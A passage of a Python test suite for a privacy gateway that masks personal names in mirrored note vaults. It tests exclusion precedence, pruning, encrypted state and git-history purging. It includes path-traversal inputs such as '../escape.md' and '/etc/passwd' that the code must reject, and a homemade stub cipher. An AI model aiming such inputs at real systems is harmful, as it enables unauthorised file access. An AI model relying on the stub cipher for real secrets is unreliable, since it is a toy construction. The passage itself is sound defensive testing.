            reloaded_legacy = ProjectPseudonymStore.load(st, "strict-add-test")
            legacy_reasons = reloaded_legacy.strict_excluded_reasons()
            self.assertEqual(legacy_reasons["reports/daily/2026-12-06.md"], "sensitive_content")
            self.assertEqual(legacy_reasons["secrets/keys.md"], "sensitive_content")
            self.assertNotIn("raw_untrusted_secret_text", json.dumps(legacy_reasons))

            # Incremental sync (force_full=False) self-heals both missing/invalid strict_reason entries.
            sync_project_mirror(cfg_manual, force_full=False)
            healed = ProjectPseudonymStore.load(st, "strict-add-test")
            self.assertEqual(
                healed.strict_excluded_reasons(),
                {
                    "notes/work-drafts/ideas.md": "manual_sensitive",
                    "reports/daily/2026-12-06.md": "blood_dosage",
                    "secrets/keys.md": "hard_secret",
                },
            )

            # 4. Invalid strict_additions patterns fail closed just like strict_allowlist.
            for bad in (("../escape.md",), ("/etc/passwd",), (".git/config",), ("bad\x00name.md",)):
                with self.assertRaises((MirrorSecurityError, ContractValidationError)):
                    ProjectMirrorConfig(
                        project_id="strict-add-bad",
                        source_root=src,
                        mirror_root=mir,
                        state_dir=st,
                        strict_additions=bad,
                    )

    def test_resolve_strict_override_specificity_fail_closed_and_sync(self) -> None:
        # 1. Direct specificity-first, fail-closed precedence checks.
        self.assertEqual(
            resolve_strict_override(
                "reports/2026-12-06.md",
                strict_allowlist=("reports/**",),
                strict_additions=("reports/2026-12-06.md",),
            ),
            "sensitive",
        )
        self.assertEqual(
            resolve_strict_override(
                "reports/public.md",
                strict_allowlist=("reports/public.md",),
                strict_additions=("reports/**",),
            ),
            "normal",
        )
        self.assertEqual(
            resolve_strict_override(
                "reports/daily/2026-12-06.md",
                strict_allowlist=("reports/**",),
                strict_additions=("reports/daily/**",),
            ),
            "sensitive",
        )
        self.assertEqual(
            resolve_strict_override(
                "reports/daily/public.md",
                strict_allowlist=("reports/daily/**",),
                strict_additions=("reports/**",),
            ),
            "normal",
        )
        # Equal specificity fails closed -> "sensitive" wins.
        self.assertEqual(
            resolve_strict_override(
                "reports/2026-12-06.md",
                strict_allowlist=("reports/2026-12-06.md",),
                strict_additions=("reports/2026-12-06.md",),
            ),
            "sensitive",
        )
        self.assertEqual(
            resolve_strict_override(
                "reports/any.md",
                strict_allowlist=("reports/**",),
                strict_additions=("reports/**",),
            ),
            "sensitive",
        )
        self.assertEqual(
            resolve_strict_override(
                "notes/other.md",
                strict_allowlist=("reports/**",),
                strict_additions=("archive/**",),
            ),
            "none",
        )

        # 2. End-to-end sync_project_mirror behavior for all three overlap scenarios.
        with tempfile.TemporaryDirectory(prefix="mir-override-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            (src / "reports").mkdir(parents=True)
            (src / "secrets").mkdir(parents=True)

            (src / "reports" / "2026-12-06.md").write_text(
                "# Daily note\nRegular prose overridden to sensitive.\n",
                encoding="utf-8",
            )
            (src / "reports" / "public.md").write_text(
                "# Public summary\nExplicitly allowed normal file.\n",
                encoding="utf-8",
            )
            (src / "reports" / "tie.md").write_text(
                "# Tie note\nExact same path in both lists must fail closed.\n",
                encoding="utf-8",
            )
            (src / "secrets" / "keys.md").write_text(
                "# Keys\nHard locked secret file.\n",
                encoding="utf-8",
            )

            # Case A: broad reports/** in allowlist + exact reports/2026-12-06.md in additions
            # plus exact tie.md in both -> both 2026-12-06.md and tie.md are STRICT, public.md is normal.
            cfg_a = ProjectMirrorConfig(
                project_id="override-a",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
                strict_allowlist=("reports/**", "reports/tie.md", "secrets/keys.md"),
                strict_additions=("reports/2026-12-06.md", "reports/tie.md"),
            )
            sync_project_mirror(cfg_a)
            store_a = ProjectPseudonymStore.load(st, "override-a")
            self.assertTrue(store_a.file_manifest["reports/2026-12-06.md"]["excluded_strict"])
            self.assertEqual(store_a.file_manifest["reports/2026-12-06.md"]["strict_reason"], "manual_sensitive")
            self.assertTrue(store_a.file_manifest["reports/tie.md"]["excluded_strict"])
            self.assertFalse(store_a.file_manifest["reports/public.md"]["excluded_strict"])
            self.assertTrue(store_a.file_manifest["secrets/keys.md"]["excluded_strict"])
            self.assertEqual(store_a.file_manifest["secrets/keys.md"]["strict_reason"], "hard_secret")

            # Case B: broad reports/** in additions + exact reports/public.md in allowlist
            # -> public.md is normal, 2026-12-06.md is STRICT.
            cfg_b = ProjectMirrorConfig(
                project_id="override-a",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
                strict_allowlist=("reports/public.md",),
                strict_additions=("reports/**",),
            )
            sync_project_mirror(cfg_b)
            store_b = ProjectPseudonymStore.load(st, "override-a")
            self.assertFalse(store_b.file_manifest["reports/public.md"]["excluded_strict"])
            self.assertTrue(store_b.file_manifest["reports/2026-12-06.md"]["excluded_strict"])
            self.assertEqual(store_b.file_manifest["reports/2026-12-06.md"]["strict_reason"], "manual_sensitive")

    def test_compute_policy_fingerprint_v22_compat_and_strict_additions_invalidation(self) -> None:
        import hashlib

        with tempfile.TemporaryDirectory(prefix="mir-fp-v22-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()

            cfg_empty = ProjectMirrorConfig(
                project_id="fp-test",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
                strict_allowlist=("notes/a.md",),
                strict_additions=(),
            )
            legacy_v22_payload = {
                "profile": cfg_empty.profile,
                "airlock_mode": cfg_empty.airlock_mode,
                "exclude_strict": bool(cfg_empty.exclude_strict),
                "strict_allowlist": sorted(cfg_empty.strict_allowlist),
                "strict_stub_text": cfg_empty.strict_stub_text,
                "custom_strip_terms": sorted(cfg_empty.custom_strip_terms),
                "disabled_mask_labels": sorted(cfg_empty.disabled_mask_labels),
                "permanent_strip_labels": sorted(cfg_empty.permanent_strip_labels),
                "extra_exclude_globs": sorted(cfg_empty.extra_exclude_globs),
            }
            expected_legacy_fp = hashlib.sha256(
                json.dumps(legacy_v22_payload, sort_keys=True, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
            ).hexdigest()
            expected_v2_payload = {
                "policy_version": masked_mirror.MIRROR_POLICY_FINGERPRINT_VERSION,
                **legacy_v22_payload,
            }
            expected_v2_fp = hashlib.sha256(
                json.dumps(expected_v2_payload, sort_keys=True, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
            ).hexdigest()

            fp_empty = masked_mirror._compute_policy_fingerprint(cfg_empty)
            # Bumped policy fingerprint version forces legacy pre-v2 mirrors to rebuild cleanly.
            self.assertNotEqual(fp_empty, expected_legacy_fp)
            self.assertEqual(fp_empty, expected_v2_fp)

            cfg_with_add = ProjectMirrorConfig(
                project_id="fp-test",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                exclude_strict=True,
                strict_allowlist=("notes/a.md",),
                strict_additions=("notes/x.md",),
            )
            fp_with_add = masked_mirror._compute_policy_fingerprint(cfg_with_add)
            self.assertNotEqual(fp_with_add, fp_empty)

    def test_read_regular_file_and_mode_nofollow_rejects_fifo_without_blocking(self) -> None:
        if not hasattr(os, "mkfifo"):
            self.skipTest("mkfifo unavailable on this platform")
        with tempfile.TemporaryDirectory(prefix="mir-fifo-") as td:
            fifo_path = Path(td) / "pipe.md"
            os.mkfifo(fifo_path)
            with self.assertRaises(MirrorSecurityError):
                masked_mirror._read_regular_file_and_mode_nofollow(fifo_path, label="fifo test")


class _StubMirrorAEAD:
    """Stdlib-only AEAD stub for encrypted mirror rotation & staged proposal tests."""

    def __init__(self, key: bytes) -> None:
        self._key = key

    def encrypt(self, nonce: bytes, data: bytes, associated_data: bytes | None) -> bytes:
        import hashlib
        import hmac

        aad = associated_data or b""
        stream = bytearray()
        counter = 0
        while len(stream) < len(data):
            stream.extend(hashlib.sha256(self._key + nonce + counter.to_bytes(4, "big")).digest())
            counter += 1
        ct = bytes(a ^ b for a, b in zip(data, stream))
        tag = hmac.new(self._key, nonce + aad + ct, hashlib.sha256).digest()[:16]
        return ct + tag

    def decrypt(self, nonce: bytes, data: bytes, associated_data: bytes | None) -> bytes:
        import hashlib
        import hmac

        if len(data) < 16:
            raise ValueError("Truncated ciphertext")
        ct, tag = data[:-16], data[-16:]
        aad = associated_data or b""
        expected = hmac.new(self._key, nonce + aad + ct, hashlib.sha256).digest()[:16]
        if not hmac.compare_digest(tag, expected):
            raise ValueError("Invalid AEAD tag")
        stream = bytearray()
        counter = 0
        while len(stream) < len(ct):
            stream.extend(hashlib.sha256(self._key + nonce + counter.to_bytes(4, "big")).digest())
            counter += 1
        return bytes(a ^ b for a, b in zip(ct, stream))


class ScheduledRotationPruningAndEncryptedKeystoreTests(unittest.TestCase):
    """Phase 3: idle-safe scheduled rotation, dead-entity pruning, and end-to-end keystore threading."""

    def test_prune_orphaned_entities_drops_dead_mappings_on_sync(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-prune-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            (src / "people").mkdir()
            (src / "people" / "Elena Vance.md").write_text(
                "Contact: Elena Vance at Meridian Grid Systems.\n",
                encoding="utf-8",
            )
            (src / "people" / "Sander Verhoeven.md").write_text(
                "Contact: Sander Verhoeven at Helios Freight Analytics.\n",
                encoding="utf-8",
            )

            cfg = ProjectMirrorConfig(
                project_id="prune-vault",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
            )
            sync_project_mirror(cfg)
            store1 = ProjectPseudonymStore.load(st, project_id="prune-vault")
            self.assertIn("Elena Vance", store1.real_to_mask)
            self.assertIn("Sander Verhoeven", store1.real_to_mask)

            # Remove Sander Verhoeven's file and sync with prune_orphaned=True.
            (src / "people" / "Sander Verhoeven.md").unlink()
            sync_project_mirror(cfg, prune_orphaned=True)
            store2 = ProjectPseudonymStore.load(st, project_id="prune-vault")
            self.assertIn("Elena Vance", store2.real_to_mask)
            self.assertNotIn("Sander Verhoeven", store2.real_to_mask)
            self.assertNotIn("Helios Freight Analytics", store2.real_to_mask)
            self.assertNotIn("Sander Verhoeven", store2.real_stem_to_mirror_stem)

    def test_onboard_and_staged_proposal_end_to_end_on_encrypted_mirror(self) -> None:
        from gateway.core.keystore import InMemoryKeyStore
        from gateway.core.masked_mirror import onboard_project_mirror, stage_mirror_proposal

        with tempfile.TemporaryDirectory(prefix="mir-enc-stage-") as td:
            root = Path(td).resolve()
            src = root / "vault_src"
            mirrors_root = root / "mirrors"
            proposals_dir = root / "proposals"
            src.mkdir()
            (src / "client.md").write_text(
                "Account owner: Clara Vance at Meridian Grid Systems.\nStatus: open\n",
                encoding="utf-8",
            )

            ks = InMemoryKeyStore()
            onboard_rep = onboard_project_mirror(
                src,
                mirrors_root=mirrors_root,
                project_id="enc-onboard",
                profile="vault",
                verify_sandbox=False,
                encrypt_at_rest=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            cfg = ProjectMirrorConfig(
                project_id=onboard_rep.entry.project_id,
                source_root=Path(onboard_rep.entry.source_root),
                mirror_root=Path(onboard_rep.entry.mirror_root),
                state_dir=Path(onboard_rep.entry.state_dir),
                profile="vault",
            )
            self.assertTrue((cfg.state_dir / ProjectPseudonymStore.ENCRYPTED_FILENAME).exists())
            self.assertFalse((cfg.state_dir / ProjectPseudonymStore.FILENAME).exists())

            # Edit mirror file using masked token.
            mir_file = cfg.mirror_root / "client.md"
            cur_mir = mir_file.read_text(encoding="utf-8")
            m_tok = re.search(r"<<PERSON_[0-9a-f]{6,16}_[1-9]\d{3,4}>>", cur_mir)
            self.assertIsNotNone(m_tok)
            assert m_tok is not None
            mir_file.write_text(
                cur_mir.replace("Status: open", f"Status: approved by {m_tok.group(0)}"),
                encoding="utf-8",
            )

            prop_store = StagedProposalStore(proposals_dir)
            proposal = stage_mirror_proposal(
                {"enc-onboard": cfg},
                store=prop_store,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertIsNotNone(proposal)
            assert proposal is not None
            self.assertEqual(len(proposal.files), 1)
            self.assertEqual(proposal.files[0].status, "ready")
            self.assertIn("Status: approved by Clara Vance", proposal.files[0].restored_content or "")

            apply_map = apply_staged_proposal(
                proposal,
                {"enc-onboard": cfg},
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertEqual(apply_map["enc-onboard"].applied_files, ("client.md",))
            self.assertIn(
                "Status: approved by Clara Vance",
                (src / "client.md").read_text(encoding="utf-8"),
            )
            # Re-sync after apply MUST preserve `.enc` encryption (zero plaintext map created).
            self.assertTrue((cfg.state_dir / ProjectPseudonymStore.ENCRYPTED_FILENAME).exists())
            self.assertFalse((cfg.state_dir / ProjectPseudonymStore.FILENAME).exists())

    def test_prune_orphaned_entities_preserves_live_files_custom_max_bytes_and_aborts_on_unreadable(self) -> None:
        from gateway.core.masked_mirror import DEFAULT_MAX_FILE_BYTES, LIVE_DIR_PREFIX

        # (a) `_live/` entity preservation (with tracked files, symlinks skipped, and even when tracked files are removed).
        with tempfile.TemporaryDirectory(prefix="mir-prune-live-") as td:
            root = Path(td).resolve()
            src, mir, st = root / "src", root / "mir", root / "state"
            src.mkdir()
            (src / "a.md").write_text("Owner: Elena Vance.\n", encoding="utf-8")
            (src / "b.md").write_text("Owner: Sander Verhoeven.\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="prune-live",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
            )
            sync_project_mirror(
                cfg,
                live_files={"calendar.md": "Upcoming sync with Clara Vance at Meridian Grid Systems.\n"},
            )
            store1 = ProjectPseudonymStore.load(st, project_id="prune-live")
            self.assertIn("Elena Vance", store1.real_to_mask)
            self.assertIn("Sander Verhoeven", store1.real_to_mask)
            self.assertIn("Clara Vance", store1.real_to_mask)

            # Place a symlink inside _live/ pointing outside mirror_root — scanner must NOT follow it.
            outside_secret = root / "outside.txt"
            outside_secret.write_text("Do not follow me\n", encoding="utf-8")
            (mir / LIVE_DIR_PREFIX / "link_outside.md").symlink_to(outside_secret)

            # Delete Sander's source file and sync with prune_orphaned=True (preserving existing _live/ files).
            (src / "b.md").unlink()
            sync_project_mirror(cfg, prune_orphaned=True)
            store2 = ProjectPseudonymStore.load(st, project_id="prune-live")
            self.assertIn("Elena Vance", store2.real_to_mask)
            self.assertIn("Clara Vance", store2.real_to_mask)
            self.assertNotIn("Sander Verhoeven", store2.real_to_mask)

            # Even if all tracked files are removed while _live/ remains, Clara Vance MUST stay preserved.
            (src / "a.md").unlink()
            sync_project_mirror(cfg, prune_orphaned=True)
            store3 = ProjectPseudonymStore.load(st, project_id="prune-live")
            self.assertIn("Clara Vance", store3.real_to_mask)
            self.assertNotIn("Elena Vance", store3.real_to_mask)

        # (b) Custom raised `config.max_file_bytes` (> DEFAULT_MAX_FILE_BYTES) preserves entities in large files.
        with tempfile.TemporaryDirectory(prefix="mir-prune-big-") as td:
            root = Path(td).resolve()
            src, mir, st = root / "src", root / "mir", root / "state"
            src.mkdir()
            big_limit = DEFAULT_MAX_FILE_BYTES + 262_144
            filler = "routine status line\n" * ((DEFAULT_MAX_FILE_BYTES // 20) + 2000)
            self.assertGreater(len(filler.encode("utf-8")), DEFAULT_MAX_FILE_BYTES)
            (src / "large.md").write_text(f"Lead: Elena Vance.\n{filler}", encoding="utf-8")
            (src / "dead.md").write_text("Lead: Sander Verhoeven.\n", encoding="utf-8")

            cfg_big = ProjectMirrorConfig(
                project_id="prune-big",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                max_file_bytes=big_limit,
            )
            sync_project_mirror(cfg_big)
            (src / "dead.md").unlink()
            sync_project_mirror(cfg_big, prune_orphaned=True)
            store_big = ProjectPseudonymStore.load(st, project_id="prune-big")
            self.assertIn("Elena Vance", store_big.real_to_mask)
            self.assertNotIn("Sander Verhoeven", store_big.real_to_mask)

        # (c) Fail-safe abort: unreadable / invalid-UTF8 / oversized tracked or _live/ file aborts vault pruning.
        with tempfile.TemporaryDirectory(prefix="mir-prune-abort-") as td:
            root = Path(td).resolve()
            src, mir, st = root / "src", root / "mir", root / "state"
            src.mkdir()
            (src / "live_keep.md").write_text("Lead: Elena Vance.\n", encoding="utf-8")
            cfg_ab = ProjectMirrorConfig(
                project_id="prune-abort",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
            )
            sync_project_mirror(cfg_ab, live_files={"ctx.md": "Notes for Clara Vance.\n"})
            store_ab = ProjectPseudonymStore.load(st, project_id="prune-abort")
            # Seed a synthetic orphan token in the vault to verify abort preserves ALL mappings.
            store_ab._vault.get_or_create("Orphan Ghost", "PERSON")
            self.assertIn("Orphan Ghost", store_ab.real_to_mask)

            mir_rel = store_ab.file_manifest["live_keep.md"]["mirror_relpath"]
            mir_file = mir / mir_rel
            orig_bytes = mir_file.read_bytes()

            # 1. Invalid UTF-8 in tracked mirror file -> abort (return 0, zero mappings removed).
            mir_file.write_bytes(b"\xff\xfe\xfd")
            self.assertEqual(store_ab.prune_orphaned_entities(mirror_root=mir), 0)
            self.assertIn("Elena Vance", store_ab.real_to_mask)
            self.assertIn("Orphan Ghost", store_ab.real_to_mask)

            # 2. Oversized tracked mirror file relative to max_file_bytes -> abort (return 0).
            mir_file.write_bytes(orig_bytes)
            self.assertEqual(store_ab.prune_orphaned_entities(mirror_root=mir, max_file_bytes=4), 0)
            self.assertIn("Elena Vance", store_ab.real_to_mask)
            self.assertIn("Orphan Ghost", store_ab.real_to_mask)

            # 3. Invalid UTF-8 in `_live/` file -> abort (return 0).
            live_bad = mir / LIVE_DIR_PREFIX / "corrupt.md"
            live_bad.write_bytes(b"\x80\x81\x82")
            self.assertEqual(store_ab.prune_orphaned_entities(mirror_root=mir), 0)
            self.assertIn("Clara Vance", store_ab.real_to_mask)
            self.assertIn("Orphan Ghost", store_ab.real_to_mask)

            # 4. Once readable again, only the true orphan is pruned while Elena + Clara survive.
            live_bad.unlink()
            removed = store_ab.prune_orphaned_entities(mirror_root=mir)
            self.assertEqual(removed, 1)
            self.assertIn("Elena Vance", store_ab.real_to_mask)
            self.assertIn("Clara Vance", store_ab.real_to_mask)
            self.assertNotIn("Orphan Ghost", store_ab.real_to_mask)


class MirrorAutoEntitySeedingTests(unittest.TestCase):
    """Integration tests for deterministic auto-seeding in onboard/sync_project_mirror."""

    @staticmethod
    def _init_git_repo_with_commit(
        repo_dir: Path,
        *,
        author_name: str,
        author_email: str,
        files: dict[str, str],
    ) -> None:
        env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "GIT_CONFIG_NOSYSTEM": "1",
            "GIT_CONFIG_GLOBAL": "/dev/null",
            "GIT_AUTHOR_NAME": author_name,
            "GIT_AUTHOR_EMAIL": author_email,
            "GIT_COMMITTER_NAME": author_name,
            "GIT_COMMITTER_EMAIL": author_email,
        }
        subprocess.run(["git", "init", "-q"], cwd=str(repo_dir), env=env, check=True)
        for rel, content in files.items():
            target = repo_dir / rel
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(content, encoding="utf-8")
        subprocess.run(["git", "add", "."], cwd=str(repo_dir), env=env, check=True)
        subprocess.run(
            ["git", "commit", "-q", "-m", "initial commit", "--no-verify"],
            cwd=str(repo_dir),
            env=env,
            check=True,
        )

    def test_onboard_and_sync_auto_seed_git_and_markdown_skip_unchanged_and_merge_external(self) -> None:
        from gateway.core.entity_seeder import SEED_STATE_JSON_FILENAME
        from gateway.core.masked_mirror import onboard_project_mirror

        with tempfile.TemporaryDirectory(prefix="mir-seed-") as td:
            root = Path(td).resolve()
            src = root / "vault_repo"
            mirrors_root = root / "mirrors"
            src.mkdir()
            (src / ".obsidian").mkdir()

            self._init_git_repo_with_commit(
                src,
                author_name="Soren Veldhuizen",
                author_email="soren@veldcore.example",
                files={
                    "People/Yael Ben-David.md": (
                        "---\n"
                        "people:\n"
                        "  - Mira Lindqvist\n"
                        "company: Solara Dynamics\n"
                        "---\n"
                        "# Note\n"
                        "## People\n"
                        "- [[Tarik Mansouri]] — Advisor\n"
                    ),
                    "notes/status.md": (
                        "Follow up with soren veldhuizen and mira lindqvist and "
                        "kalev norstrom regarding Solara Dynamics.\n"
                    ),
                },
            )

            # 1. Onboard auto-seeds git + markdown and merges caller-supplied external names.
            rep = onboard_project_mirror(
                src,
                mirrors_root=mirrors_root,
                project_id="seeded-vault",
                profile="vault",
                verify_sandbox=False,
                extra_known_names=("kalev norstrom",),
            )
            sync1 = rep.sync_result
            self.assertGreater(sync1.seeded_names_count, 0)
            self.assertGreater(sync1.seeded_orgs_count, 0)
            self.assertFalse(sync1.seeding_skipped_unchanged)

            # Metadata-only audit dict never exposes raw names or raw paths.
            sync1_dict = sync1.to_dict()
            sync1_json = json.dumps(sync1_dict)
            self.assertEqual(sync1_dict["seeded_names_count"], sync1.seeded_names_count)
            self.assertEqual(sync1_dict["seeded_orgs_count"], sync1.seeded_orgs_count)
            self.assertFalse(sync1_dict["seeding_skipped_unchanged"])
            for raw_entity in ("Soren Veldhuizen", "Mira Lindqvist", "Solara Dynamics", "kalev norstrom"):
                self.assertNotIn(raw_entity.lower(), sync1_json.lower())

            # Persisted 0600 seeded_entities.json exists in state_dir.
            state_dir = Path(rep.entry.state_dir)
            seed_json_path = state_dir / SEED_STATE_JSON_FILENAME
            self.assertTrue(seed_json_path.is_file())
            self.assertEqual(stat.S_IMODE(os.lstat(seed_json_path).st_mode), 0o600)

            # Masked mirror note must have caught rare lowercase git + markdown + external names + org!
            mir_status = Path(rep.entry.mirror_root) / "notes" / "status.md"
            masked_status = mir_status.read_text(encoding="utf-8")
            self.assertNotIn("soren veldhuizen", masked_status.lower())
            self.assertNotIn("mira lindqvist", masked_status.lower())
            self.assertNotIn("kalev norstrom", masked_status.lower())
            self.assertNotIn("solara dynamics", masked_status.lower())

            # 2. Second sync with unchanged repo/vault skips re-scanning via cached fingerprints.
            cfg = rep.entry.to_config()
            sync2 = sync_project_mirror(cfg, extra_known_names=("kalev norstrom",))
            self.assertTrue(sync2.seeding_skipped_unchanged)
            self.assertEqual(sync2.seeded_names_count, sync1.seeded_names_count)
            self.assertEqual(sync2.seeded_orgs_count, sync1.seeded_orgs_count)

    def test_sync_respects_seed_entities_false_and_handles_zero_commit_git_repo(self) -> None:
        from gateway.core.entity_seeder import SEED_STATE_JSON_FILENAME

        with tempfile.TemporaryDirectory(prefix="mir-noseed-") as td:
            root = Path(td).resolve()
            src = root / "src"
            mir = root / "mir"
            st = root / "state"
            src.mkdir()
            # Initialize an empty git repo with 0 commits.
            env = {
                "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
                "GIT_CONFIG_NOSYSTEM": "1",
                "GIT_CONFIG_GLOBAL": "/dev/null",
            }
            subprocess.run(["git", "init", "-q"], cwd=str(src), env=env, check=True)
            (src / "note.md").write_text(
                "## People\n- Soren Veldhuizen\n\nAsk soren veldhuizen today.\n",
                encoding="utf-8",
            )

            # Opt-out via seed_entities=False writes no seed cache and reports 0 seeded counts.
            cfg_off = ProjectMirrorConfig(
                project_id="no-seed-proj",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                seed_entities=False,
            )
            res_off = sync_project_mirror(cfg_off)
            self.assertEqual(res_off.seeded_names_count, 0)
            self.assertEqual(res_off.seeded_orgs_count, 0)
            self.assertFalse(res_off.seeding_skipped_unchanged)
            self.assertFalse((st / SEED_STATE_JSON_FILENAME).exists())

            # Re-enabling seeding on a 0-commit git repo never crashes and still seeds markdown!
            cfg_on = ProjectMirrorConfig(
                project_id="no-seed-proj",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
                seed_entities=True,
            )
            res_on = sync_project_mirror(cfg_on)
            self.assertGreater(res_on.seeded_names_count, 0)
            self.assertTrue((st / SEED_STATE_JSON_FILENAME).is_file())
            masked_note = (mir / "note.md").read_text(encoding="utf-8")
            self.assertNotIn("soren veldhuizen", masked_note.lower())

    def test_sync_persists_encrypted_seeded_entities_enc_with_keyfile_keystore(self) -> None:
        from gateway.core.entity_seeder import SEED_STATE_ENC_FILENAME, SEED_STATE_JSON_FILENAME
        from gateway.core.keystore import KeyFileKeyStore

        with tempfile.TemporaryDirectory(prefix="mir-seed-enc-") as td:
            root = Path(td).resolve()
            src = root / "vault"
            mir = root / "mirror"
            st = root / "state"
            key_dir = root / "keys"
            src.mkdir()
            (src / "note.md").write_text(
                "---\npeople:\n  - Soren Veldhuizen\ncompany: Solara Dynamics\n---\n"
                "Ask soren veldhuizen about Solara Dynamics.\n",
                encoding="utf-8",
            )

            ks = KeyFileKeyStore(key_dir)
            cfg = ProjectMirrorConfig(
                project_id="enc-seed-proj",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
            )
            res1 = sync_project_mirror(
                cfg,
                encrypt_at_rest=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertGreater(res1.seeded_names_count, 0)
            self.assertGreater(res1.seeded_orgs_count, 0)
            self.assertFalse(res1.seeding_skipped_unchanged)

            enc_seed = st / SEED_STATE_ENC_FILENAME
            json_seed = st / SEED_STATE_JSON_FILENAME
            self.assertTrue(enc_seed.is_file())
            self.assertFalse(json_seed.exists())
            self.assertEqual(stat.S_IMODE(os.lstat(enc_seed).st_mode), 0o600)
            raw_enc = enc_seed.read_bytes()
            self.assertNotIn(b"Soren", raw_enc)
            self.assertNotIn(b"Solara", raw_enc)

            # Second encrypted sync reloads encrypted cache and skips unchanged re-scan!
            res2 = sync_project_mirror(
                cfg,
                encrypt_at_rest=True,
                keystore=ks,
                aead_cls=_StubMirrorAEAD,
            )
            self.assertTrue(res2.seeding_skipped_unchanged)
            self.assertEqual(res2.seeded_names_count, res1.seeded_names_count)
            self.assertEqual(res2.seeded_orgs_count, res1.seeded_orgs_count)

    def test_seeded_entities_invalidate_policy_fingerprint_and_purge_history(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-seed-fp-") as td:
            root = Path(td).resolve()
            src = root / "vault"
            mir = root / "mirror"
            st = root / "state"
            src.mkdir()
            (src / "notes").mkdir()
            (src / "notes" / "status.md").write_text(
                "Ask soren veldhuizen about the timeline.\n",
                encoding="utf-8",
            )

            cfg = ProjectMirrorConfig(
                project_id="seed-fp-proj",
                source_root=src,
                mirror_root=mir,
                state_dir=st,
                profile="vault",
            )
            # Sync 1: no People note yet, so soren veldhuizen is not seeded yet.
            res1 = sync_project_mirror(cfg)
            self.assertEqual(res1.seeded_names_count, 0)
            store1 = ProjectPseudonymStore.load(st, project_id="seed-fp-proj")
            fp1 = store1.policy_fingerprint

            # Sync 2 (unchanged): fast incremental sync, same policy_fingerprint.
            res2 = sync_project_mirror(cfg)
            self.assertEqual(res2.unchanged_files, 1)
            self.assertEqual(res2.synced_files, 0)
            self.assertEqual(ProjectPseudonymStore.load(st, project_id="seed-fp-proj").policy_fingerprint, fp1)

            # Add People/Soren Veldhuizen.md without touching notes/status.md.
            (src / "People").mkdir()
            (src / "People" / "Soren Veldhuizen.md").write_text("# Soren Veldhuizen\n", encoding="utf-8")

            # Sync 3: newly seeded entity invalidates policy_fingerprint, re-masks status.md, and purges git history!
            res3 = sync_project_mirror(cfg)
            self.assertGreater(res3.seeded_names_count, 0)
            self.assertEqual(res3.unchanged_files, 0)
            store3 = ProjectPseudonymStore.load(st, project_id="seed-fp-proj")
            fp3 = store3.policy_fingerprint
            self.assertNotEqual(fp3, fp1)

            masked_status = (mir / "notes" / "status.md").read_text(encoding="utf-8")
            self.assertNotIn("soren veldhuizen", masked_status.lower())
            git_count = subprocess.run(
                ["git", "rev-list", "--count", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(git_count, "1")
            git_log_raw = subprocess.run(
                ["git", "log", "-p", "--all"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout
            self.assertNotIn("soren veldhuizen", git_log_raw.lower())

            # Sync 4 (unchanged entities): fast incremental sync!
            res4 = sync_project_mirror(cfg)
            self.assertTrue(res4.seeding_skipped_unchanged)
            self.assertEqual(res4.unchanged_files, 2)
            self.assertEqual(res4.synced_files, 0)
            self.assertEqual(ProjectPseudonymStore.load(st, project_id="seed-fp-proj").policy_fingerprint, fp3)

            # Sync 5: overriding seed_entities=False invalidates policy_fingerprint and purges history!
            res5 = sync_project_mirror(cfg, seed_entities=False)
            self.assertEqual(res5.seeded_names_count, 0)
            self.assertEqual(res5.unchanged_files, 0)
            fp5 = ProjectPseudonymStore.load(st, project_id="seed-fp-proj").policy_fingerprint
            self.assertNotEqual(fp5, fp3)
            self.assertNotEqual(fp5, fp1)
            git_count5 = subprocess.run(
                ["git", "rev-list", "--count", "HEAD"],
                cwd=str(mir),
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.assertEqual(git_count5, "1")

    def test_migrate_pseudonym_store_encryption_seed_state_roundtrip_idempotent_and_ambiguous(self) -> None:
        from gateway.core.entity_seeder import (
            EntitySeedManager,
            SEED_STATE_ENC_FILENAME,
            SEED_STATE_JSON_FILENAME,
        )
        from gateway.core.keystore import KeyFileKeyStore
        from gateway.core.masked_mirror import migrate_pseudonym_store_encryption

        with tempfile.TemporaryDirectory(prefix="mir-seed-mig-") as td:
            root = Path(td).resolve()
            src = root / "vault"
            mir = root / "mirror"
            st = root / "state"
            key_dir = root / "keys"
            src.mkdir()
            (src / "note.md").write_text(
                "---\npeople:\n  - Soren Veldhuizen\ncompany: Solara Dynamics\n---\n"
                "Ask soren veldhuizen about Solara Dynamics.\n",
                encoding="utf-8",
            )

            ks = KeyFileKeyStore(key_dir)
            cfg = ProjectMirrorConfig(
